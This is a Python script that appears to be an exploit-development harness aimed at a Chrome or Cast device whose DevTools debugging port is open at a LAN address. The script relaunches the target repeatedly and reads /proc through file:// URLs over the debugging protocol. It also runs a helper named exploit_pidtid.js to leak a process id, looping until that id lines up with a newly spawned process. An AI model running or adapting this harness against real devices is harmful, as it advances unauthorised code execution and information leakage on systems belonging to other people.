import subprocess, re, time, json
def run(cmd, timeout=20):
    try: return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_alive(): return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json", 3)
def relaunch():
    run('timeout 20 python3 /tmp/cast_relaunch.py >/dev/null 2>&1', 21)
    for _ in range(10):
        time.sleep(1)
        if cdp_alive(): return True
    return False
def list_dir(url, wait=2000):
    out=run(f"timeout 12 node /tmp/list_dir.mjs '{url}' {wait}", 13)
    try: return json.loads(out.strip().splitlines()[-1]).get('names',[])
    except Exception: return []
def evalpid():
    out=run('timeout 5 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"', 6)
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
log=open('/tmp/align_pg.log','a')
if not cdp_alive(): relaunch()
for it in range(80):
    before=set(int(n) for n in list_dir('file:///proc/') if n.isdigit())
    if not relaunch(): continue
    after=set(int(n) for n in list_dir('file:///proc/') if n.isdigit())
    new=sorted(after-before)
    P=evalpid()
    G=None
    for pid in new[:8]:
        th=list_dir(f'file:///proc/{pid}/task/')
        if len(th)>2:
            G=pid; break
    line=f"it {it} P {P} G {G} gap {(P-G) if (P is not None and G) else None} new {new[:8]}"
    print(line, flush=True); log.write(line+'\n'); log.flush()
    if P is not None and G is not None and P==G:
        print('ALIGNED P==G', P, flush=True); log.write('ALIGNED\n'); log.flush()
        break
